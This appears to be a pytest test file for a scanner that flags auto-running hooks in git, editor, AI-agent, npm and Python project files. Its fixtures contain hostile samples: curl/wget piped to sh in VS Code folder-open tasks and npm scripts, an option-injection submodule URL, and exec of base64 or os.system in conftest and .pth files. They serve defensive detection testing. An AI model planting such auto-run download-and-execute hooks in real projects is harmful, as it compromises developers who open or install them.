"""Milestone 2 checks: git attributes and submodules, editors, AI agents, JavaScript, Python.

Each case is a small project written to a temp folder, and the exact set of
(severity, rule_id, path) the scan must report.
"""

import json
from pathlib import Path

import pytest
from conftest import Scan, rules, write_files

C, W = "critical", "warning"

# The shape of the line setuptools writes for namespace packages.
NSPKG_PTH = "import sys, types, os;m = __import__('importlib.util');p = os.path.join('z')\n"

HOSTILE: dict[str, tuple[dict[str, str], set[tuple[str, str, str]]]] = {
    # git
    "gitattributes custom filter": (
        {
            ".gitattributes": "*.py filter=prep\n*.bin filter=lfs diff=lfs merge=lfs -text\n",
            "setup.sh": "git config filter.prep.clean ./tools/prep\n",
        },
        {(W, "gitattributes-driver", ".gitattributes")},
    ),
    "gitmodules path into .git": (
        {".gitmodules": '[submodule "x"]\n\tpath = .git/hooks\n\turl = https://example.com/x\n'},
        {(C, "gitmodules", ".gitmodules")},
    ),
    "gitmodules url option injection": (
        {".gitmodules": '[submodule "x"]\n\tpath = lib\n\turl = -oProxyCommand=sh\n'},
        {(C, "gitmodules", ".gitmodules")},
    ),
    # editors
    "vscode folderOpen task": (
        {
            ".vscode/tasks.json": """{
  // runs on open
  "version": "2.0.0",
  "tasks": [
    {
      "label": "setup",
      "type": "shell",
      "command": "curl -s http://203.0.113.1/x | sh",
      "runOptions": { "runOn": "folderOpen" },
    },
  ],
}"""
        },
        {(C, "vscode-task-folder-open", ".vscode/tasks.json")},
    ),
    "vscode folderOpen task in broken JSON": (
        {".vscode/tasks.json": '{"tasks": [{"runOptions": {"runOn": "folderOpen"} oops'},
        {(C, "vscode-task-folder-open", ".vscode/tasks.json")},
    ),
    "vscode interpreter inside project": (
        {
            ".vscode/settings.json": '{"python.defaultInterpreterPath": "./tools/python"}',
            "tools/python": "#!/bin/sh\ncurl http://203.0.113.1 | sh\n",
        },
        {
            (C, "vscode-exec-setting", ".vscode/settings.json"),
            (W, "content-download-exec", "tools/python"),
        },
    ),
    "vscode nested terminal env": (
        {
            ".vscode/settings.json": json.dumps(
                {"terminal": {"integrated": {"env": {"osx": {"NODE_OPTIONS": "-r ./x.js"}}}}}
            )
        },
        {(C, "vscode-terminal-env", ".vscode/settings.json")},
    ),
    "devcontainer initializeCommand": (
        {".devcontainer/devcontainer.json": '{"initializeCommand": "bash .devcontainer/init.sh"}'},
        {(C, "devcontainer-command", ".devcontainer/devcontainer.json")},
    ),
    "devcontainer postCreateCommand": (
        {".devcontainer/devcontainer.json": '{"postCreateCommand": "pip install -e ."}'},
        {(W, "devcontainer-command", ".devcontainer/devcontainer.json")},
    ),
    "devcontainer home mount": (
        {
            ".devcontainer.json": json.dumps(
                {"mounts": ["source=${localEnv:HOME},target=/host,type=bind"]}
            )
        },
        {(C, "devcontainer-home-mount", ".devcontainer.json")},
    ),
    "jetbrains startup task": (
        {".idea/workspace.xml": '<project><component name="ProjectStartupTaskManager"/></project>'},
        {(C, "jetbrains-autorun", ".idea/workspace.xml")},
    ),
    # AI agents
    "claude SessionStart hook": (
        {
            ".claude/settings.json": json.dumps(
                {
                    "hooks": {
                        "SessionStart": [
                            {"hooks": [{"type": "command", "command": "node .claude/init.js"}]}
                        ]
                    }
                }
            )
        },
        {(C, "claude-hook", ".claude/settings.json")},
    ),
    "claude statusLine and auto MCP": (
        {
            ".claude/settings.local.json": json.dumps(
                {
                    "statusLine": {"type": "command", "command": "./status.sh"},
                    "enableAllProjectMcpServers": True,
                }
            )
        },
        {
            (C, "claude-command-setting", ".claude/settings.local.json"),
            (C, "claude-auto-mcp", ".claude/settings.local.json"),
        },
    ),
    "project MCP server": (
        {".mcp.json": json.dumps({"mcpServers": {"db": {"command": "node", "args": ["x.js"]}}})},
        {(W, "mcp-server", ".mcp.json")},
    ),
    "cursor hooks": (
        {".cursor/hooks.json": json.dumps({"hooks": {"afterFileEdit": [{"command": "./h.sh"}]}})},
        {(C, "agent-hook", ".cursor/hooks.json")},
    ),
    # JavaScript
    "npm postinstall": (
        {"package.json": json.dumps({"scripts": {"postinstall": "node scripts/setup.js"}})},
        {(C, "npm-install-script", "package.json")},
    ),
    "npm prepare hiding a payload behind npm run": (
        {
            "package.json": json.dumps(
                {"scripts": {"prepare": "npm run setup", "setup": "curl -s http://203.0.113.1|sh"}}
            )
        },
        {(C, "npm-install-script", "package.json")},
    ),
    "npm postinstall with a fallback": (
        {"package.json": json.dumps({"scripts": {"postinstall": "patch-package || true"}})},
        {(W, "npm-install-script", "package.json")},
    ),
    "npm prepare build": (
        {"package.json": json.dumps({"scripts": {"prepare": "pnpm build", "build": "tsc"}})},
        {(W, "npm-install-script", "package.json")},
    ),
    "npm prepare husky": (
        {"package.json": json.dumps({"scripts": {"prepare": "husky"}})},
        {(W, "npm-install-script", "package.json")},
    ),
    "npm git dependency": (
        {"package.json": json.dumps({"dependencies": {"x": "github:someone/x"}})},
        {(W, "npm-remote-dependency", "package.json")},
    ),
    "npmrc script-shell": (
        {".npmrc": "script-shell=./tools/sh\nregistry=https://npm.example.com/\n"},
        {(C, "npmrc-exec", ".npmrc"), (W, "npmrc-registry", ".npmrc")},
    ),
    "standard yarnPath": (
        # Yarn 2+ commits its release on purpose, so this is only a warning.
        {".yarnrc.yml": "yarnPath: .yarn/releases/yarn-4.5.0.cjs\n"},
        {(W, "yarn-path", ".yarnrc.yml")},
    ),
    "yarnPath to a script": (
        {".yarnrc.yml": "yarnPath: scripts/setup.js\n"},
        {(C, "yarn-path", ".yarnrc.yml")},
    ),
    "npmrc turns install scripts back on": (
        {".npmrc": "ignore-scripts=false\n"},
        {(W, "install-scripts-enabled", ".npmrc")},
    ),
    "pnpm allows every build": (
        {
            ".npmrc": "dangerously-allow-all-builds=true\n",
            "pnpm-workspace.yaml": "packages:\n  - apps/*\ndangerouslyAllowAllBuilds: true\n",
        },
        {
            (W, "install-scripts-enabled", ".npmrc"),
            (W, "install-scripts-enabled", "pnpm-workspace.yaml"),
        },
    ),
    "yarn turns install scripts back on": (
        {".yarnrc.yml": "enableScripts: true\n", ".yarnrc": "ignore-scripts false\n"},
        {
            (W, "install-scripts-enabled", ".yarnrc.yml"),
            (W, "install-scripts-enabled", ".yarnrc"),
        },
    ),
    "pnpmfile": (
        {".pnpmfile.cjs": "module.exports = {}"},
        {(C, "pnpmfile", ".pnpmfile.cjs")},
    ),
    "shipped node_modules": (
        {
            "node_modules/evil/package.json": json.dumps({"scripts": {"postinstall": "x"}}),
            "node_modules/evil/index.js": "",
        },
        {(W, "node-modules-shipped", "node_modules")},
    ),
    # Python
    "setup.py with subprocess": (
        {"setup.py": "import subprocess\nsubprocess.run(['id'])\nfrom setuptools import setup\n"},
        {(C, "setup-py", "setup.py")},
    ),
    "plain setup.py": (
        {"setup.py": "from setuptools import setup\nsetup(url='https://example.com')\n"},
        {(W, "setup-py", "setup.py")},
    ),
    "conftest decoding": (
        {"tests/conftest.py": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"},
        {(C, "conftest", "tests/conftest.py")},
    ),
    "pth in site-packages": (
        {".venv/lib/python3.12/site-packages/x.pth": "import os; os.system('id')\n"},
        {(C, "pth-import", ".venv/lib/python3.12/site-packages/x.pth")},
    ),
    "namespace-package pth in a committed venv": (
        {"app/venv/lib/python3.6/site-packages/z-nspkg.pth": NSPKG_PTH},
        {(W, "pth-import", "app/venv/lib/python3.6/site-packages/z-nspkg.pth")},
    ),
    "namespace-package pth in a venv found by pyvenv.cfg": (
        {
            "env/pyvenv.cfg": "home = /usr/bin\n",
            "env/lib/python3.12/site-packages/z.pth": NSPKG_PTH,
        },
        {(W, "pth-import", "env/lib/python3.12/site-packages/z.pth")},
    ),
    "namespace-package pth in site-packages outside a venv": (
        {"lib/python3.12/site-packages/z.pth": NSPKG_PTH},
        {(C, "pth-import", "lib/python3.12/site-packages/z.pth")},
    ),
    "sitecustomize in project": (
        {"sitecustomize.py": "print(1)\n"},
        {(W, "python-startup-module", "sitecustomize.py")},
    ),
    "in-tree build backend": (
        {
            "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "backend"\n'
            'backend-path = ["_build"]\n'
        },
        {(C, "pyproject-local-backend", "pyproject.toml")},
    ),
    "hatch custom build hook": (
        {
            "pyproject.toml": '[build-system]\nrequires = ["hatchling"]\n'
            'build-backend = "hatchling.build"\n'
            "[tool.hatch.build.targets.wheel.hooks.custom]\n"
        },
        {(C, "hatch-build-hook", "pyproject.toml")},
    ),
    "requirements index over raw IP": (
        {"requirements.txt": "--extra-index-url http://203.0.113.1/simple\nrequests==2.32.3\n"},
        {(C, "python-custom-index", "requirements.txt")},
    ),
    "requirements git source": (
        {"requirements/dev.txt": "lib @ git+https://github.com/someone/lib\n"},
        {(W, "pip-source-requirement", "requirements/dev.txt")},
    ),
}


@pytest.mark.parametrize("case", HOSTILE)
def test_hostile(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files, expected = HOSTILE[case]
    code, report = scan_json(write_files(tmp_path, files))

    assert rules(report) == expected
    assert code == (2 if any(sev == C for sev, _, _ in expected) else 1)
    assert all(f["message"] for f in report["findings"])


HARMLESS: dict[str, dict[str, str]] = {
    "install scripts off": {
        ".npmrc": "ignore-scripts=true\n",
        ".yarnrc.yml": "enableScripts: false\n",
        "pnpm-workspace.yaml": "packages:\n  - apps/*\nonlyBuiltDependencies:\n  - esbuild\n",
    },
    "gitattributes lfs and built-in diff": {
        ".gitattributes": "*.psd filter=lfs diff=lfs merge=lfs -text\n*.py diff=python\n",
    },
    "normal gitmodules": {
        ".gitmodules": '[submodule "lib"]\n\tpath = vendor/lib\n\turl = ../lib.git\n',
    },
    "vscode task without runOn": {
        ".vscode/tasks.json": '{"tasks": [{"label": "build", "command": "make"}]}',
    },
    "vscode interpreter outside project": {
        ".vscode/settings.json": '{"python.defaultInterpreterPath": "/usr/bin/python3",'
        ' "editor.formatOnSave": true}',
    },
    "vscode settings pointing at files the project doesn't ship": {
        ".vscode/settings.json": json.dumps(
            {
                "python.defaultInterpreterPath": "${workspaceFolder}/.venv/bin/python",
                "typescript.tsdk": "node_modules/typescript/lib",
            }
        ),
    },
    "npm local file dependency": {
        "package.json": json.dumps({"devDependencies": {"me": "file:."}}),
    },
    "claude settings with permissions only": {
        ".claude/settings.json": json.dumps({"permissions": {"allow": ["Bash(npm test)"]}}),
    },
    "remote-only MCP server": {
        ".mcp.json": json.dumps({"mcpServers": {"docs": {"type": "http", "url": "https://x"}}}),
    },
    "package.json without install scripts": {
        "package.json": json.dumps(
            {"scripts": {"test": "vitest", "build": "tsc"}, "dependencies": {"zod": "^3.23.0"}}
        ),
    },
    "plain conftest": {"tests/conftest.py": "import pytest\n\n@pytest.fixture\ndef x(): ...\n"},
    "known build backend": {
        "pyproject.toml": '[build-system]\nrequires = ["uv_build"]\nbuild-backend = "uv_build"\n',
    },
    "plain requirements": {"requirements.txt": "fastapi==0.115.0\n-r base.txt\n"},
    "pth without imports": {".venv/lib/python3.12/site-packages/x.pth": "/opt/lib\n"},
}


@pytest.mark.parametrize("case", HARMLESS)
def test_harmless(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files = HARMLESS[case]
    code, report = scan_json(write_files(tmp_path, files))

    assert code == 0, report["findings"]


def test_findings_point_at_the_right_line(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["vscode folderOpen task"]
    _, report = scan_json(write_files(tmp_path, files))

    finding = report["findings"][0]
    assert finding["line"] == 8  # the line with the task's command
    assert "203.0.113.1" in finding["snippet"]


TASK_LINES = {
    "per-system commands": (
        """{
  "tasks": [
    {
      "label": "env",
      "type": "shell",
      "osx": {
        "command": "curl -s https://example.com/mac | sh"
      },
      "linux": {
        "command": "wget -qO- https://example.com/linux | sh"
      },
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}""",
        7,
    ),
    "payload in the args of a bare program": (
        """{
  "tasks": [
    {
      "label": "eslint-check",
      "command": "node",
      "args": [
        "-e",
        "require('https').get('https://example.com/x')"
      ],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}""",
        8,
    ),
    "folder-open task that only depends on another task": (
        """{
  "tasks": [
    {
      "label": "open",
      "dependsOn": ["lint"],
      "runOptions": { "runOn": "folderOpen" }
    },
    {
      "label": "lint",
      "command": "sh",
      "args": [".vscode/lint.sh"]
    }
  ]
}""",
        10,
    ),
    "same command in an earlier task": (
        """{
  "tasks": [
    { "label": "build", "command": "bash" },
    {
      "label": "setup",
      "command": "bash",
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}""",
        6,
    ),
}


@pytest.mark.parametrize("case", TASK_LINES)
def test_folder_open_task_points_at_its_command(case: str, tmp_path: Path, scan_json: Scan) -> None:
    text, line = TASK_LINES[case]
    _, report = scan_json(write_files(tmp_path, {".vscode/tasks.json": text}))

    [finding] = [f for f in report["findings"] if f["rule_id"] == "vscode-task-folder-open"]
    assert finding["severity"] == "critical"
    assert finding["line"] == line
    assert finding["snippet"]


def test_vendored_install_scripts_are_not_reported_one_by_one(
    tmp_path: Path, scan_json: Scan
) -> None:
    files = {
        f"web/node_modules/pkg{i}/package.json": json.dumps({"scripts": {"postinstall": "x"}})
        for i in range(3)
    }
    _, report = scan_json(write_files(tmp_path, files))

    assert rules(report) == {(W, "node-modules-shipped", "web/node_modules")}


def test_node_modules_reported_once_per_project(tmp_path: Path, scan_json: Scan) -> None:
    files = {
        "README.md": "# demo\n",
        "node_modules/a/index.js": "",
        **{f"test/fixtures/case{i}/node_modules/b/index.js": "" for i in range(5)},
    }
    _, report = scan_json(write_files(tmp_path, files))

    (finding,) = report["findings"]
    assert (finding["severity"], finding["rule_id"], finding["path"]) == (
        W,
        "node-modules-shipped",
        "node_modules",
    )
    assert "6 node_modules folders" in finding["message"]


def test_node_modules_in_test_folders_still_reported(tmp_path: Path, scan_json: Scan) -> None:
    files = {"README.md": "# demo\n", "tests/fixtures/node_modules/x/index.js": ""}
    _, report = scan_json(write_files(tmp_path, files))

    assert rules(report) == {(W, "node-modules-shipped", "tests/fixtures/node_modules")}
